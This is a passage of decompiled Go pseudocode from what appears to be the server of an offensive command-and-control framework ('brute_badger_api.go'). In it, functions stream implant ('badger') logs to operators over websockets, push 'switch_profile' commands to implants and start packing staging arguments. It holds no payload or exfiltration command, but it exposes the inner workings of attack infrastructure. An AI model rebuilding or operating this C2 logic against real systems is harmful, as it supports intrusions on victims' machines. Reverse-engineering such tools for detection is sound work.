  _2__QWORDs v123; // 0:krB0_16.16
  _2__QWORDs v124; // 0:krC0_16.16
  _2__QWORDs v125; // 0:krD0_16.16
  _2__QWORDs v126; // 0:kr1C0_16.16
  _2__QWORDs v127; // 0:kr1D0_16.16
  _2__QWORDs v128; // 0:kr1E0_16.16
  _2__QWORDs v129; // 0:kr220_16.16
  _2__QWORDs v130; // 0:kr240_16.16
  _2__QWORDs v131; // 0:kr260_16.16
  time.Time v132; // 0:kr00_24.24
  _3__QWORDs v133; // 0:kr100_24.24
  _3__QWORDs v134; // 0:kr128_24.24
  _3__QWORDs v135; // 0:kr140_24.24
  _3__QWORDs v136; // 0:kr168_24.24
  _3__QWORDs v137; // 0:kr180_24.24
  _4__QWORDs v138; // 0:kr40_32.32
  `_io/fs.FileInfo_error` v139; // 0:kr80_32.32
  `_io/fs.FileInfo_error` v140; // 0:kr1A0_32.32
  _9__DWORDs v141; // 0:kr1F0_36.36
  _9__DWORDs v142; // 0:kr270_36.36
  _9__DWORDs v143; // 0:kr2B4_36.36
  _9__DWORDs v144; // 0:kr2F8_36.36
  _9__DWORDs v145; // 0:kr368_36.36
  _5__QWORDs Line; // 0:kr320_40.40
  time.Time v147; // 0:rax.8,8:rbx.8,16:rcx.8

  while ( (unsigned __int64)&i <= *(_QWORD *)(v7 + 16) )
  {
    v96 = a1;
    v98 = a2;
    v100 = a3;
    v102 = a4;
    v104 = a5;
    v106 = a6;
    v108 = a7;
    runtime.morestack_noctxt(a1);
    a1 = v96;
    a2 = v98;
    a3 = v100;
    a4 = v102;
    a5 = v104;
    a6 = v106;
    a7 = v108;
  }
  v107 = a7;
  v101 = a4;
  v105 = a6;
  v103 = a5;
  v95 = a1;
  v97 = a2;
  v99 = a3;
  v132 = (time.Time)time.Now(a1);
  v90 = v132;
  if ( (v132.wall & 0x8000000000000000LL) != 0LL )
  {
    v90.ext = ((2 * v132.wall) >> 31) + 0xDD7B17F80LL;
    v90.wall = v90.wall & 0x3FFFFFFF;
  }
  v90.loc = nullptr;
  v147.wall = v90.wall;
  v147.ext = v90.ext;
  v147.loc = nullptr;
  v117.str = (uint8 *)"01-02-2006";
  v117.len = 10;
  v118 = time.Time.Format(v147, v117);
  v119 = runtime.concatstring5(
           0,
           (unsigned int)"logs/",
           5,
           v118.str,
           v118.len,
           (unsigned int)L"/",
           1,
           v103,
           v105,
           (__int64)".log",
           4);
  v61 = v119._0;
  v62 = v119._1;
  v84 = v119._0;
  for ( i = v119._1; ; v62 = i )
  {
    v138 = os.Stat(v61, v62);
    if ( (unsigned __int8)os.underlyingErrorIs(v138._2, v138._3, qword_B59870, qword_B59878) == 0 )
      break;
    time.Sleep(3000000000LL);
    v61 = v84;
  }
  v120 = os.OpenFile(v84, i, 0, 0);
  v81 = (`*os.File`)v120._0;
  if ( v120._1 != 0 )
  {
    v89 = 0;
    v8 = runtime.convTstring(v84, i);
    *(_QWORD *)&v89 = &RTYPE_string;
    *((_QWORD *)&v89 + 1) = v8;
    v121 = fmt.Sprintf("Unable to read log file: %s", 27, &v89, 1, 1);
    v78 = v121._1;
    v88 = (uint8 *)v121._0;
    v109 = (`struct { F uintptr; .autotmp_114 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_114 string }`);
    v109->.F = (uintptr)main.br_ws_handler.func1;
    v109->.autotmp_114.len = v78;
    if ( dword_B89DB0 != 0 )
    {
      v10 = runtime.gcWriteBarrier1();
      v9 = v88;
      *v10 = v88;
    }
    else
    {
      v9 = v88;
    }
    v109->.autotmp_114.str = v9;
    runtime.newproc(v109);
  }
  v110 = ($59F956B9AE086FE29EDD39B92399AAB7 *)runtime.newobject(&RTYPE_$59F956B9AE086FE29EDD39B92399AAB7);
  v110->.F = (uintptr)main.br_ws_handler.func2;
  if ( dword_B89DB0 != 0 )
  {
    v12 = runtime.gcWriteBarrier1();
    v11 = v81;
    *v12 = v81;
  }
  else
  {
    v11 = v81;
  }
  v110->.autotmp_115 = v11;
  v141 = runtime.deferproc();
  if ( v141._0 != 0 )
    return runtime.deferreturn(v141._0, v141._1, v141._2, v141._3, v141._4, v141._5, v141._6, v141._7, v141._8);
  memset(v94, 0, 88);
  v13 = runtime.makeslice(&RTYPE_uint8, 4096, 4096);
  memset(v93, 0, sizeof(v93));
  v92 = v13;
  v93[0] = 4096;
  v93[1] = 4096;
  v93[2] = `go.itab.*os.File,*io.Reader`;
  v93[3] = v81;
  v93[8] = -1;
  v93[9] = -1;
  v94[0] = v13;
  qmemcpy(&v94[1], v93, 80);
  v139 = `os.(*File).Stat`(v81);
  tab = (__int64 (__golang **)(void *))v139._0.tab;
  data = v139._0.data;
  if ( v139._1.tab != nullptr )
  {
    v86 = v139._0.data;
    v75 = (__int64 (__golang **)(void *))v139._0.tab;
    v89 = 0;
    v14 = runtime.convTstring(v84, i);
    *(_QWORD *)&v89 = &RTYPE_string;
    *((_QWORD *)&v89 + 1) = v14;
    v122 = fmt.Sprintf("Unable to read log file: %s ", 28, &v89, 1, 1);
    v78 = v122._1;
    v88 = (uint8 *)v122._0;
    v111 = (`struct { F uintptr; .autotmp_116 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_116 string }`);
    v111->.F = (uintptr)main.br_ws_handler.func3;
    v111->.autotmp_116.len = v78;
    if ( dword_B89DB0 != 0 )
    {
      v16 = runtime.gcWriteBarrier1();
      v15 = v88;
      *v16 = v88;
    }
    else
    {
      v15 = v88;
    }
    v111->.autotmp_116.str = v15;
    runtime.newproc(v111);
    tab = v75;
    data = v86;
  }
  v17 = tab[7](data);
  v18 = (bufio.Reader *)v94;
  while ( 2 )
  {
    v70 = v17;
    v87 = v18;
    v20 = ((__int64 (__golang *)(bufio.Reader *))`bufio.(*Reader).ReadLine`)(v18);
    while ( 1 )
    {
      v73 = v22;
      v85 = v20;
      v74 = v21;
      if ( off_B4E000 == v24 )
      {
        v68 = v23;
        if ( (unsigned __int8)runtime.ifaceeq(v24, v25, off_B4E008) != 0 )
          break;
        v20 = v85;
        v22 = v73;
        v23 = v68;
      }
      if ( v23 != 0 )
      {
        v43 = (unsigned int)__sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E0, 0, 1);
        if ( (_DWORD)v43 != 0 )
          `sync.(*Mutex).lockSlow`(&stru_B898E0);
        v133 = time.Now(v43);
        v134 = time.Time.Add(v133._0, v133._1, v133._2, qword_B22798);
        v107[12] = v134._0;
        v107[13] = v134._1;
        if ( dword_B89DB0 != 0 )
        {
          v44 = runtime.gcWriteBarrier2();
          *v44 = (void *)v134._2;
          v44[1] = (void *)v107[14];
        }
        v107[14] = v134._2;
        v45 = `github.com/gorilla/websocket.(*Conn).WriteMessage`(v107, 2, v85, v73, v74);
        v46 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E0, 1);
        if ( (_DWORD)v46 != 0 )
        {
          v77 = v45;
          `sync.(*Mutex).unlockSlow`(&stru_B898E0, v46);
          v45 = v77;
        }
        if ( v45 != 0 )
        {
          v145 = ((_9__DWORDs (__golang *)(_QWORD))*(_QWORD *)(*v107 + 24LL))(v107[1]);
          return runtime.deferreturn(v145._0, v145._1, v145._2, v145._3, v145._4, v145._5, v145._6, v145._7, v145._8);
        }
      }
      else
      {
        v82 = runtime.concatstring2(v79, v20, v22, unk_90EFF0, 1)._0;
        v47 = (unsigned int)__sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E0, 0, 1);
        if ( (_DWORD)v47 != 0 )
          `sync.(*Mutex).lockSlow`(&stru_B898E0);
        v135 = time.Now(v47);
        v136 = time.Time.Add(v135._0, v135._1, v135._2, qword_B22798);
        v107[12] = v136._0;
        v107[13] = v136._1;
        if ( dword_B89DB0 != 0 )
        {
          v48 = runtime.gcWriteBarrier2();
          *v48 = (void *)v136._2;
          v48[1] = (void *)v107[14];
        }
        v107[14] = v136._2;
        v137 = runtime.stringtoslicebyte(0);
        v49 = `github.com/gorilla/websocket.(*Conn).WriteMessage`(v107, 2, v137._0, v137._1, v137._2);
        v50 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E0, 1);
        if ( (_DWORD)v50 != 0 )
        {
          v76 = v49;
          `sync.(*Mutex).unlockSlow`(&stru_B898E0, v50);
          v49 = v76;
        }
        if ( v49 != 0 )
        {
          v144 = ((_9__DWORDs (__golang *)(_QWORD))*(_QWORD *)(*v107 + 24LL))(v107[1]);
          return runtime.deferreturn(v144._0, v144._1, v144._2, v144._3, v144._4, v144._5, v144._6, v144._7, v144._8);
        }
      }
      Line = `bufio.(*Reader).ReadLine`(v87);
      v20 = Line._0;
      v22 = Line._1;
      v21 = Line._2;
      v23 = Line._3;
      v24 = (RTYPE **)Line._4;
    }
    v129 = `os.(*File).Seek`(v81, 0, 1);
    if ( v129._1 != 0 )
    {
      v89 = 0;
      v26 = runtime.convTstring(v84, i);
      *(_QWORD *)&v89 = &RTYPE_string;
      *((_QWORD *)&v89 + 1) = v26;
      v123 = fmt.Sprintf("Unable to read log file: %s ", 28, &v89, 1, 1);
      v78 = v123._1;
      v88 = (uint8 *)v123._0;
      v112 = (`struct { F uintptr; .autotmp_117 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_117 string }`);
      v112->.F = (uintptr)main.br_ws_handler.func4;
      v112->.autotmp_117.len = v78;
      if ( dword_B89DB0 != 0 )
      {
        v28 = runtime.gcWriteBarrier1();
        v27 = v88;
        *v28 = v88;
      }
      else
      {
        v27 = v88;
      }
      v112->.autotmp_117.str = v27;
      runtime.newproc(v112);
    }
    do
    {
      time.Sleep(1000000000);
      v140 = `os.(*File).Stat`(v81);
      v66 = (__int64 (__golang **)(void *))v140._0.tab;
      v67 = v140._0.data;
      if ( v140._1.tab != nullptr )
      {
        v83 = v140._0.data;
        v89 = 0;
        v51 = runtime.convTstring(v84, i);
        *(_QWORD *)&v89 = &RTYPE_string;
        *((_QWORD *)&v89 + 1) = v51;
        v126 = fmt.Sprintf("Unable to read log file: %s ", 28, &v89, 1, 1);
        v78 = v126._1;
        v88 = (uint8 *)v126._0;
        v114 = (`struct { F uintptr; .autotmp_118 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_118 string }`);
        v114->.F = (uintptr)main.br_ws_handler.func5;
        v114->.autotmp_118.len = v78;
        if ( dword_B89DB0 != 0 )
        {
          v53 = runtime.gcWriteBarrier1();
          v52 = v88;
          *v53 = v88;
        }
        else
        {
          v52 = v88;
        }
        v114->.autotmp_118.str = v52;
        runtime.newproc(v114);
        v66 = (__int64 (__golang **)(void *))v140._0.tab;
        v67 = v83;
      }
      v54 = v66[7](v67);
      v55 = v54 < v70;
    }
    while ( v54 == v70 );
    v71 = v54;
    if ( v55 )
    {
      v30 = `os.(*File).Seek`(v81, 0, 0)._1;
      if ( v30 != 0 )
      {
        v131 = ((_2__QWORDs (__golang *)(__int64))*(_QWORD *)(v30 + 24))(v29);
        v89 = 0;
        v31 = runtime.convTstring(v131._0, v131._1);
        *(_QWORD *)&v89 = &RTYPE_string;
        *((_QWORD *)&v89 + 1) = v31;
        v124 = fmt.Sprintf("Error seeking file: %s", 22, &v89, 1, 1);
        v78 = v124._1;
        v88 = (uint8 *)v124._0;
        v113 = (`struct { F uintptr; .autotmp_120 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_119 string }`);
        v113->.F = (uintptr)main.br_ws_handler.func6;
        v113->.autotmp_120.len = v78;
        if ( dword_B89DB0 == 0 )
        {
          v32 = v88;
          goto LABEL_39;
        }
LABEL_38:
        v36 = runtime.gcWriteBarrier1();
        v32 = v88;
        *v36 = v88;
        goto LABEL_39;
      }
    }
    else
    {
      v34 = `os.(*File).Seek`(v81, v129._0, 0)._1;
      if ( v34 != 0 )
      {
        v130 = ((_2__QWORDs (__golang *)(__int64))*(_QWORD *)(v34 + 24))(v33);
        v89 = 0;
        v35 = runtime.convTstring(v130._0, v130._1);
        *(_QWORD *)&v89 = &RTYPE_string;
        *((_QWORD *)&v89 + 1) = v35;
        v125 = fmt.Sprintf("Error seeking file: %s", 22, &v89, 1, 1);
        v78 = v125._1;
        v88 = (uint8 *)v125._0;
        v113 = (`struct { F uintptr; .autotmp_120 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_120 string }`);
        v113->.F = (uintptr)main.br_ws_handler.func7;
        v113->.autotmp_120.len = v78;
        if ( dword_B89DB0 != 0 )
          goto LABEL_38;
        v32 = v88;
LABEL_39:
        v113->.autotmp_120.str = v32;
        runtime.newproc(v113);
      }
    }
    p_bufio.Reader = (bufio.Reader *)runtime.newobject(&RTYPE_bufio.Reader);
    v37 = (uint8 *)runtime.makeslice(&RTYPE_uint8, 4096, 4096);
    memset(&v91.buf.len, 0, 80);
    v91.buf.array = v37;
    v91.buf.len = 4096;
    v91.buf.cap = 4096;
    v91.rd.tab = `go.itab.*os.File,*io.Reader`;
    v91.rd.data = v81;
    v91.lastByte = -1;
    v91.lastRuneSize = -1;
    if ( dword_B89DB0 != 0 )
      runtime.wbMove(&RTYPE_bufio.Reader, p_bufio.Reader, &v91);
    *p_bufio.Reader = v91;
    if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
      `sync.(*Mutex).lockSlow`(&stru_B898E8);
    v65 = runtime.mapaccess2_faststr(&`RTYPE_map[string][]string`, qword_B590A0, v95, v97)._1;
    v38 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( v38 != 0 )
    {
      v69 = v65;
      `sync.(*Mutex).unlockSlow`(&stru_B898E8, v38);
      v65 = v69;
    }
    if ( v65 != 0 )
    {
      if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
        `sync.(*Mutex).lockSlow`(&stru_B898E8);
      v39 = (_QWORD **)runtime.mapaccess1_faststr(&`RTYPE_map[string][]string`, qword_B590A0, v95, v97);
      if ( v39[1] == nullptr )
        runtime.panicIndex(0, v40, 0);
      v41 = (*v39)[1];
      if ( v101 == v41 && (unsigned __int8)runtime.memequal(**v39, v99, v41) != 0 )
      {
        v42 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
        if ( (_DWORD)v42 != 0 )
          `sync.(*Mutex).unlockSlow`(&stru_B898E8, v42);
        v18 = p_bufio.Reader;
        v17 = v71;
        continue;
      }
      v56 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
      if ( (_DWORD)v56 != 0 )
        `sync.(*Mutex).unlockSlow`(&stru_B898E8, v56);
      v127 = runtime.concatstring2(0, "Operator disconnected (badger): ", 32, v95, v97);
      v78 = v127._1;
      v88 = (uint8 *)v127._0;
      v115 = (`struct { F uintptr; .autotmp_121 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_121 string }`);
      v115->.F = (uintptr)main.br_ws_handler.func8;
      v115->.autotmp_121.len = v78;
      if ( dword_B89DB0 != 0 )
      {
        v58 = runtime.gcWriteBarrier1();
        v57 = v88;
        *v58 = v88;
      }
      else
      {
        v57 = v88;
      }
      v115->.autotmp_121.str = v57;
      runtime.newproc(v115);
      v143 = ((_9__DWORDs (__golang *)(_QWORD))*(_QWORD *)(*v107 + 24LL))(v107[1]);
      return runtime.deferreturn(v143._0, v143._1, v143._2, v143._3, v143._4, v143._5, v143._6, v143._7, v143._8);
    }
    else
    {
      v128 = runtime.concatstring2(0, "Operator disconnected: (badger)", 31, v95, v97);
      v78 = v128._1;
      v88 = (uint8 *)v128._0;
      v116 = (`struct { F uintptr; .autotmp_122 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_122 string }`);
      v116->.F = (uintptr)main.br_ws_handler.func9;
      v116->.autotmp_122.len = v78;
      if ( dword_B89DB0 != 0 )
      {
        v60 = runtime.gcWriteBarrier1();
        v59 = v88;
        *v60 = v88;
      }
      else
      {
        v59 = v88;
      }
      v116->.autotmp_122.str = v59;
      runtime.newproc(v116);
      v142 = ((_9__DWORDs (__golang *)(_QWORD))*(_QWORD *)(*v107 + 24LL))(v107[1]);
      return runtime.deferreturn(v142._0, v142._1, v142._2, v142._3, v142._4, v142._5, v142._6, v142._7, v142._8);
    }
  }
}


/* ---- main.br_ws_handler.func1  @ ./brute_badger_api.go:2323  ---- */


/* ---- main.br_ws_handler.func2  @ ./brute_badger_api.go:2325  ---- */


/* ---- main.br_ws_handler.func3  @ ./brute_badger_api.go:2330  ---- */


/* ---- main.br_ws_handler.func4  @ ./brute_badger_api.go:2358  ---- */


/* ---- main.br_ws_handler.func5  @ ./brute_badger_api.go:2364  ---- */


/* ---- main.br_ws_handler.func6  @ ./brute_badger_api.go:2371  ---- */


/* ---- main.br_ws_handler.func7  @ ./brute_badger_api.go:2376  ---- */


/* ---- main.br_ws_handler.func8  @ ./brute_badger_api.go:2391  ---- */


/* ---- main.br_ws_handler.func9  @ ./brute_badger_api.go:2397  ---- */


/* ---- main.br_switch_profile  @ ./brute_badger_api.go:2406  ---- */
// main.br_switch_profile
__int64 __golang main.br_switch_profile(__int64 a1, __int64 a2, __int64 a3, __int64 a4, __int64 a5)
{
  __int64 v5; // r14
  _QWORD *v6; // rax
  void *v7; // rdx
  _QWORD *v8; // rax
  void *v9; // rcx
  _QWORD *v10; // rax
  __int64 v11; // rdx
  void **v12; // r11
  __int64 *v13; // rdx
  __int64 v14; // r8
  __int64 v15; // rdx
  unsigned __int32 v16; // edx
  __int64 v17; // rcx
  __int64 v19; // rax
  _QWORD *v20; // rax
  __int64 v21; // rdx
  void **v22; // r11
  _QWORD *v23; // rax
  __int64 v24; // rdx
  void **v25; // r11
  _QWORD *v26; // rax
  __int64 v27; // r8
  void **v28; // r11
  _QWORD *v29; // rax
  void *v30; // r8
  char v31; // bl
  __int64 v32; // rbx
  char v33; // [rsp+3Fh] [rbp-1A9h]
  __int64 v34; // [rsp+40h] [rbp-1A8h]
  __int64 v35; // [rsp+50h] [rbp-198h]
  __int64 v36; // [rsp+58h] [rbp-190h]
  __int64 v37; // [rsp+60h] [rbp-188h]
  __int64 v38; // [rsp+68h] [rbp-180h]
  __int64 v39; // [rsp+80h] [rbp-168h]
  __int64 v40; // [rsp+88h] [rbp-160h]
  __int64 v41; // [rsp+88h] [rbp-160h]
  __int64 v42; // [rsp+88h] [rbp-160h]
  __int64 v43; // [rsp+90h] [rbp-158h] BYREF
  __int64 v44; // [rsp+98h] [rbp-150h]
  __int128 v45; // [rsp+A0h] [rbp-148h] BYREF
  __int128 v46; // [rsp+B0h] [rbp-138h]
  __int128 v47; // [rsp+C0h] [rbp-128h]
  _BYTE v48[280]; // [rsp+D0h] [rbp-118h] BYREF
  __int64 v49; // [rsp+1F0h] [rbp+8h]
  __int64 v50; // [rsp+1F8h] [rbp+10h]
  __int64 v51; // [rsp+1F8h] [rbp+10h]
  __int64 v52; // [rsp+200h] [rbp+18h]
  __int64 v53; // [rsp+200h] [rbp+18h]
  __int64 v54; // [rsp+208h] [rbp+20h]
  __int64 v55; // [rsp+210h] [rbp+28h]
  `struct { F uintptr; .autotmp_26 string }` *`p_struct { F uintptr; .autotmp_26 string }`; // 0:rax.8
  __QWORD__BYTE v57; // 0:kr00_16.16
  __QWORD__BYTE v58; // 0:kr20_16.16
  _2__QWORDs v59; // 0:kr30_16.16
  _2__QWORDs v60; // 0:kr40_16.16
  _2__QWORDs v61; // 0:kr50_16.16

  while ( (unsigned __int64)&v43 <= *(_QWORD *)(v5 + 16) )
  {
    v49 = a1;
    v51 = a2;
    v53 = a3;
    v54 = a4;
    v55 = a5;
    runtime.morestack_noctxt(a1);
    a1 = v49;
    a2 = v51;
    a3 = v53;
    a4 = v54;
    a5 = v55;
  }
  v52 = a3;
  v44 = a4;
  v50 = a2;
  v43 = a5;
  v36 = a1;
  v37 = runtime.makemap_small(a1);
  v6 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v37, "access", 6);
  *v6 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v7 = (void *)v6[1];
    *runtime.gcWriteBarrier1() = v7;
  }
  v6[1] = &unk_B2D6C8;
  v8 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v37, "status", 6);
  *v8 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v9 = (void *)v8[1];
    *runtime.gcWriteBarrier1() = v9;
  }
  v8[1] = &unk_B2D6C0;
  v40 = runtime.convT64(v36);
  v10 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v37, "task", 4);
  *v10 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v12 = runtime.gcWriteBarrier2();
    v11 = v40;
    *v12 = (void *)v40;
    v12[1] = (void *)v10[1];
  }
  else
  {
    v11 = v40;
  }
  v10[1] = v11;
  v57 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v43, "profile", 7);
  if ( v57._1 != 0 )
  {
    if ( *(RTYPE **)v57._0 == &RTYPE_string )
    {
      v13 = *(__int64 **)(v57._0 + 8LL);
      v14 = *v13;
      v15 = v13[1];
    }
    else
    {
      v15 = 0;
      v14 = 0;
    }
    if ( *(RTYPE **)v57._0 == &RTYPE_string )
    {
      v38 = v14;
      v34 = v15;
      if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
      {
        `sync.(*Mutex).lockSlow`(&stru_B898E8);
        v15 = v34;
        v14 = v38;
      }
      v31 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, qword_B59108, v14, v15)._1;
      v16 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
      if ( v16 != 0 )
      {
        v33 = v31;
        `sync.(*Mutex).unlockSlow`(&stru_B898E8, v16);
        v31 = v33;
      }
      if ( v31 != 0 )
      {
        v58 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v43, "bgrlist", 7);
        if ( v58._1 != 0 )
        {
          v59 = main.interface2slice(*(_QWORD *)v58._0, *(_QWORD *)(v58._0 + 8LL));
          v32 = v59._1;
          v17 = 0;
          while ( v32 > v17 )
          {
            v35 = v17;
            v45 = 0;
            v46 = 0;
            v47 = 0;
            memset(v48, 0, 272);
            *(_QWORD *)&v46 = v48;
            v19 = runtime.fastrand();
            HIDWORD(v45) = v19;
            v39 = runtime.makemap_small(v19);
            v60 = runtime.concatstring2(0, "switch_profile ", 15, v38, v34);
            v41 = runtime.convTstring(v60._0, v60._1);
            v20 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v39, &unk_84C135, 3);
            *v20 = &RTYPE_string;
            if ( dword_B89DB0 != 0 )
            {
              v22 = runtime.gcWriteBarrier2();
              v21 = v41;
              *v22 = (void *)v41;
              v22[1] = (void *)v20[1];
            }
            else
            {
              v21 = v41;
            }
            v20[1] = v21;
            v42 = runtime.convTstring(*(_QWORD *)(16 * v35 + v59._0), *(_QWORD *)(16 * v35 + v59._0 + 8));
            v23 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v39, "badger", 6);
            *v23 = &RTYPE_string;
            if ( dword_B89DB0 != 0 )
            {
              v25 = runtime.gcWriteBarrier2();
              v24 = v42;
              *v25 = (void *)v42;
              v25[1] = (void *)v23[1];
            }
            else
            {
              v24 = v42;
            }
            v23[1] = v24;
            v26 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, &v45, "bgr_cmd", 7);
            *v26 = &`RTYPE_map[string]interface {}`;
            if ( dword_B89DB0 != 0 )
            {
              v28 = runtime.gcWriteBarrier2();
              v27 = v39;
              *v28 = (void *)v39;
              v28[1] = (void *)v26[1];
            }
            else
            {
              v27 = v39;
            }
            v26[1] = v27;
            main.br_set_bgr_cmd(17, v50, v52, v44, (__int64)&v45);
            v29 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v37, "status", 6);
            *v29 = &RTYPE_bool;
            if ( dword_B89DB0 != 0 )
            {
              v30 = (void *)v29[1];
              *runtime.gcWriteBarrier1() = v30;
            }
            v29[1] = &unk_B2D6C8;
            v61 = runtime.concatstring2(
                    0,
                    "Profile changed for badger: ",
                    28,
                    *(_QWORD *)(16 * v35 + v59._0),
                    *(_QWORD *)(16 * v35 + v59._0 + 8));
            `p_struct { F uintptr; .autotmp_26 string }` = (`struct { F uintptr; .autotmp_26 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_26 string }`);
            `p_struct { F uintptr; .autotmp_26 string }`->.F = (uintptr)main.br_switch_profile.func1;
            `p_struct { F uintptr; .autotmp_26 string }`->.autotmp_26.len = v61._1;
            if ( dword_B89DB0 != 0 )
              *runtime.gcWriteBarrier1() = (void *)v61._0;
            `p_struct { F uintptr; .autotmp_26 string }`->.autotmp_26.str = (uint8 *)v61._0;
            runtime.newproc(`p_struct { F uintptr; .autotmp_26 string }`);
            v17 = v35 + 1;
            v32 = v59._1;
          }
        }
      }
    }
  }
  return main.write_websocket(v44, v37);
}


/* ---- main.br_switch_profile.func1  @ ./brute_badger_api.go:2429  ---- */


/* ---- main.pack_staging_args  @ ./brute_badger_api.go:2469  ---- */
// main.pack_staging_args
_3__QWORDs __golang main.pack_staging_args(
        __int64 a1,
        __int64 a2,
        __int64 a3,
        unsigned __int64 a4,
        __int64 a5,
        __int64 a6,
        __int64 a7,
        unsigned __int64 a8,
        __int64 a9,
        __int64 a10,
        unsigned __int64 a11,
        __int64 a12,
        __int64 a13)
{
  __int64 v13; // r14
  _QWORD *v14; // rax
  __int64 v15; // rax
  unsigned __int64 v16; // rcx
  unsigned __int64 v17; // rcx
  __int64 v18; // rax
  unsigned __int64 v19; // rcx
  __int64 v20; // rdx
  unsigned __int64 i; // rbx
  _BYTE *v22; // rdx
  unsigned __int64 v23; // rbx
  __int64 v24; // rsi
  __int64 v25; // rcx
  unsigned __int64 v26; // rbx
  unsigned __int64 v27; // rdx
  unsigned __int64 v28; // rcx
  __int64 v29; // rax
  unsigned __int64 v30; // rbx
  unsigned __int64 v31; // rbx
  __int64 v32; // rdx
  int *v33; // rsi
  __int64 v34; // rax
  unsigned __int64 v35; // rcx
  __int64 v36; // rdx
  unsigned __int64 j; // rbx
  unsigned __int64 v38; // r8
  bool v39; // cc
  unsigned __int64 v40; // rbx
  int *v41; // rdx
  __int64 v42; // rax
  unsigned __int64 v43; // r8
  unsigned __int64 v44; // rbx
  __int64 v45; // rax
  int *v46; // rcx
  __int64 v47; // rax
  unsigned __int64 v48; // rcx
  __int64 v49; // rdx
  signed __int64 k; // rbx
  signed __int64 v51; // r8
  bool v52; // cc
  unsigned __int64 v53; // rbx
  int *v54; // rdx
  __int64 v55; // rax
  unsigned __int64 v56; // rdx
  unsigned __int64 v57; // rbx
  unsigned __int64 v58; // r8
  __int64 v59; // rsi
  __int64 v60; // rax
  unsigned __int64 v61; // rcx
  __int64 v62; // rbx
  __int64 v63; // rax
  __int64 v64; // rax
  unsigned __int64 v65; // rcx
  __int64 v66; // rdx
  unsigned __int64 m; // rbx
  __int64 v68; // rax
  int *v69; // rcx
  unsigned __int64 v70; // rdx
  unsigned __int64 v71; // rbx
  unsigned __int64 v72; // r8
  __int64 v73; // rsi
  __int64 v74; // rax
  unsigned __int64 v75; // rcx
  unsigned __int64 v79; // r8
  bool v80; // cf
  unsigned __int64 v81; // rbx
  int *v82; // rdx
  __int64 v83; // rax
  unsigned __int64 v84; // r8
  bool v85; // cc
  unsigned __int64 v86; // rbx
  __int64 v87; // rdx
  __int64 v88; // rax
  unsigned __int64 v89; // rbx
  unsigned __int64 v90; // rbx
  signed __int64 v91; // rbx
  unsigned __int64 v92; // rbx
  int v93; // [rsp+5h] [rbp-FFh]
  int v94; // [rsp+Dh] [rbp-F7h] BYREF
  int v95; // [rsp+11h] [rbp-F3h] BYREF
  int v96; // [rsp+15h] [rbp-EFh] BYREF
  int v97; // [rsp+19h] [rbp-EBh]
  int v98; // [rsp+1Dh] [rbp-E7h] BYREF
  char v99; // [rsp+21h] [rbp-E3h]
  int v100; // [rsp+22h] [rbp-E2h] BYREF
  char v101; // [rsp+26h] [rbp-DEh]
  int v102; // [rsp+27h] [rbp-DDh] BYREF
  char v103; // [rsp+2Bh] [rbp-D9h]
  unsigned __int64 v104; // [rsp+2Ch] [rbp-D8h]
  unsigned __int64 v105; // [rsp+34h] [rbp-D0h]
  unsigned __int64 v106; // [rsp+3Ch] [rbp-C8h] BYREF
  unsigned __int64 v107; // [rsp+44h] [rbp-C0h]
  unsigned __int64 v108; // [rsp+4Ch] [rbp-B8h]
  unsigned __int64 v109; // [rsp+54h] [rbp-B0h]
  __int64 v110; // [rsp+5Ch] [rbp-A8h]
  __int64 v111; // [rsp+64h] [rbp-A0h]
  __int64 v112; // [rsp+6Ch] [rbp-98h]
  unsigned __int64 v113; // [rsp+74h] [rbp-90h]
  unsigned __int64 v114; // [rsp+7Ch] [rbp-88h]
  __int64 v115; // [rsp+84h] [rbp-80h]
  unsigned __int64 v116; // [rsp+8Ch] [rbp-78h]
  unsigned __int64 v117; // [rsp+94h] [rbp-70h]
  _BYTE v118[9]; // [rsp+A3h] [rbp-61h] BYREF
  _BYTE *v119; // [rsp+ACh] [rbp-58h]
  int *v120; // [rsp+B4h] [rbp-50h]
  int *v121; // [rsp+BCh] [rbp-48h]
  int *v122; // [rsp+C4h] [rbp-40h]
  _QWORD *v123; // [rsp+CCh] [rbp-38h]
  int *v124; // [rsp+D4h] [rbp-30h]
  __int64 v125; // [rsp+DCh] [rbp-28h]
  __int64 v126; // [rsp+E4h] [rbp-20h]
  __int64 v127; // [rsp+ECh] [rbp-18h]
